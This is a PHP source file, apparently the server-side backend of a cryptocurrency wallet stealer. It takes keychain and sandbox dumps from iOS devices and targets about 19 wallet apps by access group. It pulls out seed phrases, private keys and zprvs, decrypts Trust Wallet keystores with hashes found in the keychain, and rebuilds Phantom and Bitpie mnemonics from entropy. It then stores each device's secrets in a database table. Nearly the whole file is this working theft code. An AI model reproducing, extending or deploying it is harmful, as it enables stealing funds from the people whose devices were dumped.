<?php
declare(strict_types=1);

namespace WarLib;

use kornrunner\Keccak;
use PDO;
use Throwable;

/**
 * Port of decrypt_payload_all.py — decrypt war JSON using export-derived keys only.
 */
final class WarDecrypt
{
    /** @var array<string, list<string>> */
    private const WALLET_ACCESS_GROUPS = [
        'bitpie' => ['2BFB48Q7AB.com.bitpie.wallet'],
        'trustwallet' => ['9873B38DWV.com.sixdays.trust', 'group.com.sixdays.trust'],
        'imtoken' => ['33TTGQRSP8.im.token.app', 'group.im.token.app'],
        'phantom' => ['74UR4AUZ34.app.phantom', 'group.app.phantom.appsflyer.keychain'],
        'uniswap' => ['JH3UHGZD75.com.uniswap.mobile'],
        'bitget' => ['KKTVFHS52S.com.bitkeep.os', 'group.com.bitkeep.os.appsflyer.keychain'],
        'metamask' => ['48XVW22RCG.io.metamask.MetaMask'],
        'tronlink' => ['2GRA8Q4F9H.com.tronlink.hdwallet', 'group.com.tronlink.walletconnect'],
        'coin98' => ['4JLUM47S98.coin98.crypto.finance.insights'],
        'solflare' => ['983455LDJ5.com.solflare.mobile', 'group.com.solflare.mobile.appsflyer.keychain'],
        'exodus' => ['VK5Q293EVL.exodus-movement.exodus', 'VK5Q293EVL.exodusmovement.exodus'],
        'tonkeeper' => ['CT523DK2KC.com.jbig.tonkeeper.shared'],
        'tonhub' => ['4CFQ3FG324.com.tonhub.app', 'group.com.tonhub.app.appsflyer.keychain'],
        'okx' => [
            'AV45L23823.com.okex.OKExAppstoreFull',
            'CSTMA2CT39.com.okex.OKExAppstoreFullBFTX',
            'group.com.okx.wallet.walletconnect',
            'group.com.OKEx.walletconnectFull',
        ],
        'coinbase_wallet' => ['BH32JXCQWU.com.bakkenbaeck.token'],
        'mytonwallet' => ['Y54Z4K69Z9.org.mytonwallet.app'],
        'ronin_wallet' => ['768T27S278.com.skymavis.Genesis'],
        'global_wallet' => ['PBVM2VS547.com.global.wallet.ios', 'group.com.global.wallet.ios'],
        'krystal' => [],
    ];

    /** Substring needles (agrp/service/account), aligned with pe_main p7_walletRules. */
    /** @var array<string, list<string>> */
    private const WALLET_AGR_NEEDLES = [
        'bitpie' => ['bitpie'],
        'trustwallet' => ['sixdays.trust', 'group.com.sixdays'],
        'imtoken' => ['im.token', 'imtoken', 'token.im', 'group.im.token'],
        'phantom' => ['app.phantom'],
        'uniswap' => ['uniswap'],
        'bitget' => ['bitkeep', 'bg@@'],
        'metamask' => ['io.metamask', 'metamask'],
        'tronlink' => ['tronlink'],
        'coin98' => ['coin98'],
        'solflare' => ['solflare'],
        'exodus' => ['exodus'],
        'tonkeeper' => ['tonkeeper', 'jbig.tonkeeper'],
        'tonhub' => ['tonhub'],
        'okx' => ['okinc.okex', 'okex', 'com.okx', 'okx.wallet'],
        'coinbase_wallet' => ['org.toshi', 'bakkenbaeck.token'],
        'mytonwallet' => ['mytonwallet', 'org.mytonwallet'],
        'ronin_wallet' => ['skymavis'],
        'global_wallet' => ['tokenpocket', 'global.wallet', 'pro.tokenpocket'],
        'krystal' => ['kyrd.krystal', 'krystal'],
    ];

    /** keychain.wallets dump keys from pe_worker p7 grouping. */
    /** @var array<string, list<string>> */
    private const WALLET_DUMP_KEYS = [
        'bitpie' => ['bitpie'],
        'trustwallet' => ['trustwallet'],
        'imtoken' => ['imtoken'],
        'phantom' => ['phantom'],
        'uniswap' => ['uniswap'],
        'bitget' => ['bitget'],
        'metamask' => ['metamask'],
        'tronlink' => ['tronlink'],
        'coin98' => ['coin98'],
        'solflare' => ['solflare'],
        'exodus' => ['exodus'],
        'tonkeeper' => ['tonkeeper'],
        'tonhub' => ['tonhub'],
        'okx' => ['okx'],
        'coinbase_wallet' => ['coinbase', 'coinbase_wallet'],
        'mytonwallet' => ['mytonwallet'],
        'ronin_wallet' => ['ronin', 'ronin_wallet'],
        'global_wallet' => ['tokenpocket', 'global_wallet'],
        'krystal' => ['krystal'],
    ];

    /**
     * @param array<string,mixed> $data war payload
     * @return array<string,mixed> formatted export (mnemonics/privateKeys/zprvs)
     */
    public static function decrypt(array $data): array
    {
        $walletApps = self::discoverWallets($data);
        $rawResults = [];
        self::extractPlaintextKeychain($data, $rawResults);
        self::extractPhantomEntropy($data, $rawResults);
        self::decryptTrustUtcHash($data, $rawResults);
        self::processBitpie($data, $rawResults);
        return self::formatExport($rawResults, $walletApps);
    }

    /**
     * Write decrypted.json beside war payload and optionally ingest secrets.
     *
     * @param array<string,mixed> $data
     * @return array{path:string,export:array<string,mixed>}|null
     */
    /**
     * @return array{path:string,export:array<string,mixed>}|null
     */
    public static function saveExport(array $export, string $outputPath): ?array
    {
        $outputPath = rtrim($outputPath, '/');
        if ($outputPath === '') {
            return null;
        }
        if (is_dir($outputPath)) {
            $outputPath = rtrim($outputPath, '/') . '/decrypted.json';
        } elseif (!str_ends_with(strtolower($outputPath), '.json')) {
            $outputPath = rtrim($outputPath, '/') . '/decrypted.json';
        }
        $dir = dirname($outputPath);
        if (!is_dir($dir) && !@mkdir($dir, 0755, true) && !is_dir($dir)) {
            return null;
        }
        $json = json_encode($export, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
        if ($json === false) {
            return null;
        }
        if (file_put_contents($outputPath, $json) === false) {
            return null;
        }
        return ['path' => $outputPath, 'export' => $export];
    }

    public static function processBundle(array $data, string $dir, ?PDO $pdo = null, ?int $deviceId = null): ?array
    {
        try {
            $outputPath = self::resolveOutputPath($dir);
            $payloadPath = self::ensurePayloadFile($data, $dir);
            $export = null;
            if ($payloadPath !== null && self::shouldUsePython()) {
                $export = self::tryPythonDecrypt($payloadPath, $outputPath);
            }
            if ($export === null) {
                $export = self::decrypt($data);
                $saved = self::saveExport($export, $outputPath);
                if ($saved === null) {
                    return null;
                }
            } else {
                $saved = ['path' => $outputPath, 'export' => $export];
            }
            if ($pdo !== null && $deviceId !== null && $deviceId > 0) {
                self::ingestSecrets($pdo, $deviceId, $export, 'war_decrypt');
            }
            return $saved;
        } catch (Throwable $e) {
            error_log('[WarDecrypt] ' . $e->getMessage());
            return null;
        }
    }

    public static function shouldUsePython(): bool
    {
        $engine = self::cfg('WAR_DECRYPT_ENGINE', '');
        if (is_string($engine) && strtolower($engine) === 'php') {
            return false;
        }
        if (is_string($engine) && strtolower($engine) === 'python') {
            return self::findPythonScript() !== null && self::findPythonBinary() !== null;
        }
        return self::findPythonScript() !== null && self::findPythonBinary() !== null;
    }

    public static function findPythonScript(): ?string
    {
        $env = self::cfg('WAR_DECRYPT_PYTHON_SCRIPT', '');
        if (is_string($env) && $env !== '' && is_file($env)) {
            return $env;
        }
        $candidates = [
            dirname(__DIR__, 2) . '/tools/python/decrypt_war.py',
            dirname(__DIR__, 3) . '/tools/python/decrypt_war.py',
        ];
        foreach ($candidates as $path) {
            if (is_file($path)) {
                return $path;
            }
        }
        $dir = __DIR__;
        for ($i = 0; $i < 8; $i++) {
            $path = $dir . '/tools/python/decrypt_war.py';
            if (is_file($path)) {
                return $path;
            }
            $parent = dirname($dir);
            if ($parent === $dir) {
                break;
            }
            $dir = $parent;
        }
        return null;
    }

    public static function findPythonBinary(): ?string
    {
        // Do not call is_executable(): open_basedir follows venv symlinks to /usr/bin/python3.
        $env = self::cfg('WAR_DECRYPT_PYTHON', '');
        if (is_string($env) && $env !== '') {
            return $env;
        }
        $root = defined('SERVER_ROOT') ? rtrim((string) SERVER_ROOT, '/') : '';
        foreach ([$root . '/.venv-war/bin/python3'] as $venvPy) {
            if ($root !== '' && is_file($venvPy)) {
                return $venvPy;
            }
        }
        if (\function_exists('shell_exec')) {
            $path = trim((string) \shell_exec('command -v python3 2>/dev/null || command -v python 2>/dev/null'));
            if ($path !== '') {
                return $path;
            }
        }
        return 'python3';
    }

    /**
     * @return array<string,mixed>|null
     */
    public static function tryPythonDecrypt(string $payloadPath, string $outputPath): ?array
    {
        $script = self::findPythonScript();
        $py = self::findPythonBinary();
        if ($script === null || $py === null || !is_file($payloadPath)) {
            return null;
        }
        $outDir = dirname($outputPath);
        if (!is_dir($outDir) && !@mkdir($outDir, 0755, true) && !is_dir($outDir)) {
            return null;
        }
        $cmd = sprintf(
            '%s %s %s -o %s 2>&1',
            escapeshellarg($py),
            escapeshellarg($script),
            escapeshellarg($payloadPath),
            escapeshellarg($outputPath)
        );
        \exec($cmd, $lines, $code);
        if ($code !== 0) {
            error_log('[WarDecrypt] python exit ' . $code . ': ' . implode("\n", $lines));
            return null;
        }
        if (!is_file($outputPath)) {
            return null;
        }
        $export = json_decode((string) file_get_contents($outputPath), true);
        return is_array($export) ? $export : null;
    }

    private static function resolveOutputPath(string $dir): string
    {
        $dir = rtrim($dir, '/');
        if ($dir === '') {
            return 'decrypted.json';
        }
        if (is_dir($dir)) {
            return $dir . '/decrypted.json';
        }
        if (str_ends_with(strtolower($dir), '.json')) {
            return $dir;
        }
        return $dir . '/decrypted.json';
    }

    /** @param array<string,mixed> $data */
    private static function ensurePayloadFile(array $data, string $dir): ?string
    {
        $dir = rtrim($dir, '/');
        if ($dir === '' || !is_dir($dir)) {
            return null;
        }
        $payloadPath = $dir . '/payload.bin';
        if (is_file($payloadPath)) {
            return $payloadPath;
        }
        $json = json_encode($data, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
        if ($json === false) {
            return null;
        }
        if (file_put_contents($payloadPath, $json) === false) {
            return null;
        }
        return $payloadPath;
    }

    /**
     * @param array<string,mixed> $export
     */
    public static function ingestSecrets(PDO $pdo, int $deviceId, array $export, string $source = 'war_decrypt'): void
    {
        $now = date('Y-m-d H:i:s');
        foreach ($export as $walletName => $entry) {
            if (!is_array($entry)) {
                continue;
            }
            foreach ($entry['mnemonics'] ?? [] as $row) {
                $m = trim((string) ($row['mnemonic'] ?? ''));
                if ($m === '') {
                    continue;
                }
                if (self::secretExists($pdo, $deviceId, (string) $walletName, $m, '')) {
                    continue;
                }
                self::insertSecret($pdo, $deviceId, (string) $walletName, '', $m, '', $source, ['type' => 'mnemonic'], $now);
            }
            foreach ($entry['privateKeys'] ?? [] as $row) {
                $pk = trim((string) ($row['privateKey'] ?? ''));
                if ($pk === '') {
                    continue;
                }
                if (self::secretExists($pdo, $deviceId, (string) $walletName, '', $pk)) {
                    continue;
                }
                self::insertSecret($pdo, $deviceId, (string) $walletName, '', '', $pk, $source, ['type' => 'private_key'], $now);
            }
            foreach ($entry['zprvs'] ?? [] as $row) {
                $z = trim((string) ($row['zprv'] ?? ''));
                if ($z === '') {
                    continue;
                }
                if (self::secretExists($pdo, $deviceId, (string) $walletName, '', $z)) {
                    continue;
                }
                self::insertSecret($pdo, $deviceId, (string) $walletName, '', '', $z, $source, ['type' => 'zprv'], $now);
            }
        }
    }

    /** @param array<string,mixed> $data @param array<string,mixed> $results */
    private static function extractPlaintextKeychain(array $data, array &$results): void
    {
        $wallets = $data['keychain']['wallets'] ?? [];
        if (!is_array($wallets)) {
            return;
        }

        $exodus = [];
        foreach ($wallets['exodus']['items'] ?? [] as $item) {
            if (!is_array($item)) {
                continue;
            }
            $j = self::kcJson($item);
            if (is_array($j) && isset($j['mnemonic'])) {
                $exodus[] = ['source' => $item['account'] ?? '', 'mnemonic' => $j['mnemonic']];
            }
        }
        if ($exodus !== []) {
            $results['exodus'] = ['method' => 'keychain_plaintext', 'wallets' => $exodus];
        }

        foreach ($wallets['coin98']['items'] ?? [] as $item) {
            if (!is_array($item) || ($item['account'] ?? '') !== 'WALLET_SECURE_BACKUP') {
                continue;
            }
            $j = self::kcJson($item);
            if (!is_array($j)) {
                continue;
            }
            $uniq = [];
            foreach ($j as $w) {
                if (!is_array($w)) {
                    continue;
                }
                $m = (string) ($w['mnemonic'] ?? '');
                if ($m === '' || isset($uniq[$m])) {
                    continue;
                }
                $uniq[$m] = [
                    'mnemonic' => $m,
                    'privateKey' => $w['privateKey'] ?? null,
                    'address' => $w['address'] ?? null,
                ];
            }
            if ($uniq !== []) {
                $results['coin98'] = [
                    'method' => 'keychain_plaintext',
                    'unique_mnemonics' => array_values($uniq),
                ];
            }
        }

        $uni = ['mnemonics' => [], 'private_keys' => []];
        foreach ($wallets['uniswap']['items'] ?? [] as $item) {
            if (!is_array($item)) {
                continue;
            }
            $acc = (string) ($item['account'] ?? '');
            $s = self::kcUtf8($item);
            if ($s === null || $s === '') {
                continue;
            }
            if (str_starts_with($acc, 'com.uniswap.mobile.mnemonic.')) {
                $uni['mnemonics'][] = ['account' => $acc, 'mnemonic' => $s];
            } elseif (str_starts_with($acc, 'com.uniswap.mobile.privateKey.')) {
                $uni['private_keys'][] = ['account' => $acc, 'zprv' => $s];
            }
        }
        if ($uni['mnemonics'] !== [] || $uni['private_keys'] !== []) {
            $results['uniswap'] = ['method' => 'keychain_plaintext'] + $uni;
        }
    }

    /** @param array<string,mixed> $data @param array<string,mixed> $results */
    private static function extractPhantomEntropy(array $data, array &$results): void
    {
        $found = [];
        foreach ($data['keychain']['wallets']['phantom']['items'] ?? [] as $item) {
            if (!is_array($item)) {
                continue;
            }
            $accHex = (string) ($item['account'] ?? '');
            $acc = $accHex;
            if ($accHex !== '' && preg_match('/^[0-9a-fA-F]+$/', $accHex) === 1) {
                $bin = hex2bin($accHex);
                $acc = $bin !== false ? $bin : $accHex;
            }
            if (!str_contains($acc, '.vault.seed.') && !str_ends_with($acc, '.seed')) {
                continue;
            }
            $j = self::kcJson($item);
            if (!is_array($j) || !isset($j['entropy']) || !is_array($j['entropy'])) {
                continue;
            }
            $ent = $j['entropy'];
            $bytes = '';
            for ($i = 0; $i < count($ent); $i++) {
                if (!isset($ent[(string) $i])) {
                    continue 2;
                }
                $bytes .= chr((int) $ent[(string) $i]);
            }
            try {
                $phrase = Bip39::entropyToMnemonic($bytes);
                $found[] = [
                    'vault_id' => $j['identifier'] ?? null,
                    'name' => $j['name'] ?? null,
                    'mnemonic' => $phrase,
                ];
            } catch (Throwable) {
            }
        }
        if ($found !== []) {
            $results['phantom'] = ['method' => 'entropy_to_bip39', 'wallets' => $found];
        }
    }

    /** @param array<string,mixed> $data @param array<string,mixed> $results */
    private static function decryptTrustUtcHash(array $data, array &$results): void
    {
        $utcHashes = [];
        foreach ($data['keychain']['wallets']['trustwallet']['items'] ?? [] as $item) {
            if (!is_array($item)) {
                continue;
            }
            $acc = (string) ($item['account'] ?? '');
            if (!str_starts_with($acc, 'trustwalletUTC--') || str_contains($acc, 'Migration') || str_contains($acc, 'hd-wallet')) {
                continue;
            }
            $parts = explode('trustwalletUTC--', $acc, 2);
            $key = explode('-keystore', $parts[1] ?? '')[0];
            $utcHashes[$key] = self::kcUtf8($item);
        }

        $sandbox = $data['sandbox']['trust_wallet'] ?? null;
        if (!is_array($sandbox)) {
            return;
        }

        $entries = [];
        foreach ($sandbox as $fname => $b64) {
            if (!is_string($b64) || $b64 === '') {
                continue;
            }
            $raw = base64_decode($b64, true);
            if ($raw === false) {
                continue;
            }
            $ks = json_decode($raw, true);
            if (!is_array($ks) || !isset($ks['crypto']) || !is_array($ks['crypto'])) {
                continue;
            }
            $tsKey = str_contains((string) $fname, 'UTC--') ? explode('UTC--', (string) $fname, 2)[1] : '';
            $pwd = $utcHashes[$tsKey] ?? null;
            $entry = [
                'file' => $fname,
                'method' => 'keychain_utc_hash',
                'password_source' => 'trustwalletUTC--' . $tsKey,
            ];
            if ($pwd === null || $pwd === '') {
                $entry['status'] = 'failed';
                $entry['reason'] = 'no matching UTC hash in keychain';
            } else {
                $pt = self::decryptEthKeystore($ks['crypto'], $pwd);
                if ($pt === null) {
                    $entry['status'] = 'failed';
                    $entry['reason'] = 'MAC mismatch with UTC hash';
                } else {
                    $entry['status'] = 'success';
                    $entry['mnemonic'] = $pt;
                    $entry['keystore_id'] = $ks['id'] ?? null;
                }
            }
            $entries[] = $entry;
        }
        if ($entries !== []) {
            $results['trustwallet'] = $entries;
        }
    }

    /** @param array<string,mixed> $data @param array<string,mixed> $results */
    private static function processBitpie(array $data, array &$results): void
    {
        $entropyHex = null;
        foreach ($data['keychain']['wallets']['bitpie']['items'] ?? [] as $item) {
            if (!is_array($item)) {
                continue;
            }
            $acc = $item['account'] ?? '';
            $s = self::kcUtf8($item);
            if ($acc === 'seedPhraseEntropy') {
                $entropyHex = $s;
            }
        }
        $out = ['keychain_items' => count($data['keychain']['wallets']['bitpie']['items'] ?? [])];
        if ($entropyHex !== null && $entropyHex !== '') {
            try {
                $ent = hex2bin($entropyHex);
                if ($ent === false) {
                    throw new \RuntimeException('invalid entropy hex');
                }
                $out['status'] = 'success';
                $out['method'] = 'keychain_seedPhraseEntropy_to_bip39';
                $out['entropy_hex'] = $entropyHex;
                $out['mnemonic'] = Bip39::entropyToMnemonic($ent);
            } catch (Throwable $e) {
                $out['status'] = 'failed';
                $out['reason'] = $e->getMessage();
            }
        } else {
            $out['status'] = 'partial';
            $out['reason'] = 'no seedPhraseEntropy in keychain';
        }
        $results['bitpie'] = $out;
    }

    /** @param array<string,mixed> $crypto */
    private static function decryptEthKeystore(array $crypto, string $password): ?string
    {
        $kp = $crypto['kdfparams'] ?? null;
        if (!is_array($kp)) {
            return null;
        }
        $salt = hex2bin((string) ($kp['salt'] ?? ''));
        $ciphertext = hex2bin((string) ($crypto['ciphertext'] ?? ''));
        $iv = hex2bin((string) ($crypto['cipherparams']['iv'] ?? ''));
        $macExpected = hex2bin((string) ($crypto['mac'] ?? ''));
        $dklen = (int) ($kp['dklen'] ?? 32);
        if ($salt === false || $ciphertext === false || $iv === false || $macExpected === false) {
            return null;
        }

        $kdf = (string) ($crypto['kdf'] ?? '');
        if ($kdf === 'scrypt') {
            $n = (int) ($kp['n'] ?? 0);
            $r = (int) ($kp['r'] ?? 8);
            $p = (int) ($kp['p'] ?? 1);
            if ($n <= 1 || ($n & ($n - 1)) !== 0) {
                return null;
            }
            $lgN = (int) round(log($n, 2));
            $derived = \Scrypt::calculate($password, $salt, $lgN, $r, $p, $dklen);
        } elseif ($kdf === 'pbkdf2') {
            $derived = hash_pbkdf2('sha256', $password, $salt, (int) ($kp['c'] ?? 262144), $dklen, true);
        } else {
            return null;
        }

        $encKey = substr($derived, 0, 16);
        $macKey = substr($derived, 16, 16);
        $mac = Keccak::hash($macKey . $ciphertext, 256, true);
        if (!hash_equals($macExpected, $mac)) {
            return null;
        }
        $pt = openssl_decrypt($ciphertext, 'aes-128-ctr', $encKey, OPENSSL_RAW_DATA, $iv);
        return $pt === false ? null : $pt;
    }

    /** @param array<string,mixed> $item */
    private static function kcRaw(array $item): string
    {
        $dh = $item['dataHex'] ?? '';
        if (!is_string($dh) || $dh === '') {
            return '';
        }
        $bin = hex2bin($dh);
        return $bin === false ? '' : $bin;
    }

    /** @param array<string,mixed> $item */
    private static function kcUtf8(array $item): ?string
    {
        $raw = self::kcRaw($item);
        if ($raw === '') {
            return null;
        }
        if (!mb_check_encoding($raw, 'UTF-8')) {
            return null;
        }
        return $raw;
    }

    /** @param array<string,mixed> $item @return array<string,mixed>|null */
    private static function kcJson(array $item): ?array
    {
        $s = self::kcUtf8($item);
        if ($s === null || $s === '' || !in_array($s[0], ['{', '['], true)) {
            return null;
        }
        $j = json_decode($s, true);
        return is_array($j) ? $j : null;
    }

    /** @param array<string,mixed> $data @return list<string> */
    private static function discoverWallets(array $data): array
    {
        $found = [];
        foreach (self::WALLET_ACCESS_GROUPS as $wallet => $groups) {
            if (self::itemsForWallet($data, $wallet) !== []) {
                $found[] = $wallet;
            }
        }
        if (isset($data['sandbox']['trust_wallet']) && !in_array('trustwallet', $found, true)) {
            $found[] = 'trustwallet';
        }
        sort($found);
        return $found;
    }

    /** @param array<string,mixed> $data @return list<array<string,mixed>> */
    private static function itemsForWallet(array $data, string $walletName): array
    {
        $groups = array_flip(self::WALLET_ACCESS_GROUPS[$walletName] ?? []);
        $needles = self::WALLET_AGR_NEEDLES[$walletName] ?? [];
        $out = [];
        $seen = [];
        $add = static function (array $item) use (&$out, &$seen): void {
            $key = (string) ($item['accessGroup'] ?? '') . "\0"
                . (string) ($item['account'] ?? '') . "\0"
                . (string) ($item['service'] ?? '') . "\0"
                . (string) ($item['dataHex'] ?? '');
            if (isset($seen[$key])) {
                return;
            }
            $seen[$key] = true;
            $out[] = $item;
        };
        foreach (['genp', 'inet', 'keys', 'cert'] as $tname) {
            foreach ($data['keychain']['tables'][$tname]['items'] ?? [] as $item) {
                if (!is_array($item)) {
                    continue;
                }
                $ag = (string) ($item['accessGroup'] ?? '');
                if (isset($groups[$ag])) {
                    $add($item);
                    continue;
                }
                $hay = strtolower($ag . ' ' . (string) ($item['service'] ?? '') . ' ' . (string) ($item['account'] ?? ''));
                foreach ($needles as $needle) {
                    $n = strtolower((string) $needle);
                    if ($n !== '' && str_contains($hay, $n)) {
                        $add($item);
                        break;
                    }
                }
            }
        }
        foreach (self::WALLET_DUMP_KEYS[$walletName] ?? [$walletName] as $dumpKey) {
            foreach ($data['keychain']['wallets'][$dumpKey]['items'] ?? [] as $item) {
                if (is_array($item)) {
                    $add($item);
                }
            }
        }
        return $out;
    }

    /**
     * @param array<string,mixed> $rawResults
     * @param list<string> $walletApps
     * @return array<string,mixed>
     */
    private static function formatExport(array $rawResults, array $walletApps): array
    {
        $out = [];
        foreach ($walletApps as $name) {
            $raw = $rawResults[$name] ?? null;
            [$mnemonics, $privateKeys, $zprvs] = self::collectSecrets($raw);
            if ($mnemonics === [] && $privateKeys === [] && $zprvs === []) {
                continue;
            }
            $entry = [];
            if ($mnemonics !== []) {
                $entry['mnemonics'] = $mnemonics;
            }
            if ($privateKeys !== []) {
                $entry['privateKeys'] = $privateKeys;
            }
            if ($zprvs !== []) {
                $entry['zprvs'] = $zprvs;
            }
            $out[$name] = $entry;
        }
        return $out;
    }

    /**
     * @param mixed $raw
     * @return array{0:list<array{mnemonic:string}>,1:list<array{privateKey:string}>,2:list<array{zprv:string}>}
     */
    private static function collectSecrets(mixed $raw): array
    {
        $mnemonics = [];
        $privateKeys = [];
        $zprvs = [];
        $seenM = [];
        $seenP = [];
        $seenZ = [];

        $addM = static function (?string $m) use (&$mnemonics, &$seenM): void {
            if ($m === null || $m === '' || isset($seenM[$m])) {
                return;
            }
            $seenM[$m] = true;
            $mnemonics[] = ['mnemonic' => $m];
        };
        $addP = static function (?string $k) use (&$privateKeys, &$seenP): void {
            if ($k === null || $k === '' || isset($seenP[$k])) {
                return;
            }
            $seenP[$k] = true;
            $privateKeys[] = ['privateKey' => $k];
        };
        $addZ = static function (?string $z) use (&$zprvs, &$seenZ): void {
            if ($z === null || $z === '' || isset($seenZ[$z])) {
                return;
            }
            $seenZ[$z] = true;
            $zprvs[] = ['zprv' => $z];
        };

        if (is_array($raw)) {
            if (isset($raw['mnemonic'])) {
                $addM((string) $raw['mnemonic']);
            }
            foreach ($raw['wallets'] ?? [] as $w) {
                if (!is_array($w)) {
                    continue;
                }
                $addM(isset($w['mnemonic']) ? (string) $w['mnemonic'] : null);
                $addP(isset($w['privateKey']) ? (string) $w['privateKey'] : null);
            }
            foreach ($raw['unique_mnemonics'] ?? [] as $w) {
                if (!is_array($w)) {
                    continue;
                }
                $addM(isset($w['mnemonic']) ? (string) $w['mnemonic'] : null);
                $addP(isset($w['privateKey']) ? (string) $w['privateKey'] : null);
            }
            foreach ($raw['mnemonics'] ?? [] as $w) {
                if (is_string($w)) {
                    $addM($w);
                } elseif (is_array($w)) {
                    $addM(isset($w['mnemonic']) ? (string) $w['mnemonic'] : null);
                }
            }
            foreach ($raw['private_keys'] ?? [] as $w) {
                if (!is_array($w)) {
                    continue;
                }
                $addP(isset($w['privateKey']) ? (string) $w['privateKey'] : null);
                if (isset($w['zprv'])) {
                    $addZ((string) $w['zprv']);
                }
            }
            if (array_is_list($raw)) {
                foreach ($raw as $item) {
                    if (is_array($item) && isset($item['mnemonic'])) {
                        $addM((string) $item['mnemonic']);
                    }
                }
            }
        }

        return [$mnemonics, $privateKeys, $zprvs];
    }

    private static function secretExists(PDO $pdo, int $deviceId, string $walletName, string $mnemonic, string $privateKey): bool
    {
        if ($mnemonic !== '') {
            $st = $pdo->prepare('SELECT id FROM device_wallet_secrets WHERE device_id=? AND wallet_name=? AND mnemonic=? LIMIT 1');
            $st->execute([$deviceId, $walletName, $mnemonic]);
            if ($st->fetch()) {
                return true;
            }
        }
        if ($privateKey !== '') {
            $st = $pdo->prepare('SELECT id FROM device_wallet_secrets WHERE device_id=? AND wallet_name=? AND private_key=? LIMIT 1');
            $st->execute([$deviceId, $walletName, $privateKey]);
            if ($st->fetch()) {
                return true;
            }
        }
        return false;
    }

    /** @param array<string,mixed> $extra */
    private static function insertSecret(
        PDO $pdo,
        int $deviceId,
        string $walletName,
        string $address,
        string $mnemonic,
        string $privateKey,
        string $source,
        array $extra,
        string $now
    ): void {
        $st = $pdo->prepare(
            'INSERT INTO device_wallet_secrets (device_id, wallet_id, wallet_name, address, mnemonic, private_key, source, extra_json, created_at, updated_at)
             VALUES (?,?,?,?,?,?,?,?,?,?)'
        );
        $st->execute([
            $deviceId,
            null,
            $walletName,
            $address,
            $mnemonic,
            $privateKey,
            $source,
            json_encode($extra, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '{}',
            $now,
            $now,
        ]);
    }

    private static function cfg(string $key, mixed $default = null): mixed
    {
        if (defined($key)) {
            $v = constant($key);
            if ($v !== null && $v !== '') {
                return $v;
            }
        }
        $v = getenv($key);
        if ($v === false || $v === '') {
            return $default;
        }
        return $v;
    }
}
